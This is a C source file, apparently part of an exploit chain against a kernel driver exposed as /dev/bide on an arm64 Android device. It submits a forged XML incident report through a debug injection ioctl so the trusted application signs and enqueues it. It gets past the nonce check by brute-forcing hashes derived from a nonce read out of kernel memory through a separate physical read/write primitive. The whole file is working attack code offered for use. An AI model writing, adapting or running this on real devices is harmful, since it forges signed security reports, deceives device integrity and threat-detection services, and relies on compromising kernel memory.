// bide_inject.c - call BIDE_IOCTL_INJECT_REPORT (128) on /dev/bide.
//
// The kernel's report_inject_incident() (compiled in this userdebug build)
// takes a caller-supplied kbide XML report, hashes it, asks the blackber TA
// to sign it via 2002 (report_sign_and_package), and enqueues the signed
// bundle for JBIDE/DDT.  The only gate is ctl_check_nonce(), i.e. SHA-512
// over bide_ctl.c's own bide_nonce_t (ctx at 0xffffffc00162af18, nonce at
// +0x28), which we read through the KGSL physical R/W.
//
// Struct layout must match drivers/bide/bide.h on arm64:
//   bide_reports_t { u32 size; u32 offset; u8 heap; u8 can_heap; pad[6];
//                    u8 *kbide; u8 stack[1024]; u8 tzbide[1024]; u8 sig[64]; }
//   bide_inject_report_cmd_t { u8 nonce_hash[64]; bide_reports_t report; }
//
// Build (aarch64):
//   aarch64-linux-android27-clang -O2 -o bide_inject bide_inject.c
// Usage: bide_inject <ctl_hashes.bin> <report.xml>
//   ctl_hashes.bin = N*64 bytes, SHA-512(ctl_nonce || counter_le64).
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <unistd.h>

#define KBIDE_START_SIZE 1024
#define BIDE_MAX_REPORT_SIZE 1024
#define ECC256_SIG_SIZE 64
#define BIDE_IOCTL_INJECT_REPORT 128

typedef struct {
    uint32_t kbide_size;
    uint32_t kbide_offset;
    uint8_t is_kbide_on_heap;
    uint8_t can_kbide_be_on_heap;
    uint8_t pad[6];
    uint8_t *kbide;
    uint8_t kbide_stack[KBIDE_START_SIZE];
    uint8_t tzbide[BIDE_MAX_REPORT_SIZE];
    uint8_t sig[ECC256_SIG_SIZE];
} bide_reports_t;

typedef struct {
    uint8_t nonce_hash[64];
    bide_reports_t report;
} bide_inject_t;

_Static_assert(sizeof(bide_reports_t) == 2136, "bide_reports_t layout");
_Static_assert(sizeof(bide_inject_t) == 2200, "bide_inject_t layout");

int main(int argc, char **argv)
{
    if (argc != 3) {
        fprintf(stderr, "usage: %s <ctl_hashes.bin> <report.xml>\n", argv[0]);
        return 2;
    }
    FILE *hf = fopen(argv[1], "rb");
    if (!hf) { perror(argv[1]); return 2; }
    static uint8_t hashes[256 * 64];
    size_t hn = fread(hashes, 1, sizeof(hashes), hf);
    fclose(hf);
    if (hn < 64 || hn % 64) { fprintf(stderr, "bad hashes\n"); return 2; }
    int nhash = (int)(hn / 64);

    FILE *xf = fopen(argv[2], "rb");
    if (!xf) { perror(argv[2]); return 2; }
    static uint8_t xml[KBIDE_START_SIZE];
    size_t xn = fread(xml, 1, sizeof(xml) - 1, xf);
    fclose(xf);
    if (xn == 0 || xn >= sizeof(xml)) { fprintf(stderr, "bad xml\n"); return 2; }
    xml[xn] = 0;

    static bide_inject_t in;
    memset(&in, 0, sizeof(in));
    in.report.kbide_size = (uint32_t)xn + 1;
    in.report.kbide_offset = (uint32_t)xn;
    in.report.is_kbide_on_heap = 0;
    in.report.can_kbide_be_on_heap = 1;
    in.report.kbide = NULL; /* kernel uses kbide_stack */
    memcpy(in.report.kbide_stack, xml, xn + 1);

    int fd = open("/dev/bide", O_RDWR);
    if (fd < 0) { perror("/dev/bide"); return 1; }

    for (int c = 0; c < nhash; c++) {
        memcpy(in.nonce_hash, hashes + c * 64, 64);
        errno = 0;
        int rc = ioctl(fd, BIDE_IOCTL_INJECT_REPORT, &in);
        printf("ctr=%d rc=%d errno=%d\n", c, rc, errno);
        fflush(NULL);
        if (rc == 0) {
            printf("INJECT OK ctr=%d xml_len=%zu\n", c, xn);
            close(fd);
            return 0;
        }
        if (errno != ESTALE) {
            printf("stop: errno=%d\n", errno);
            close(fd);
            return 1;
        }
    }
    printf("no counter matched\n");
    close(fd);
    return 1;
}
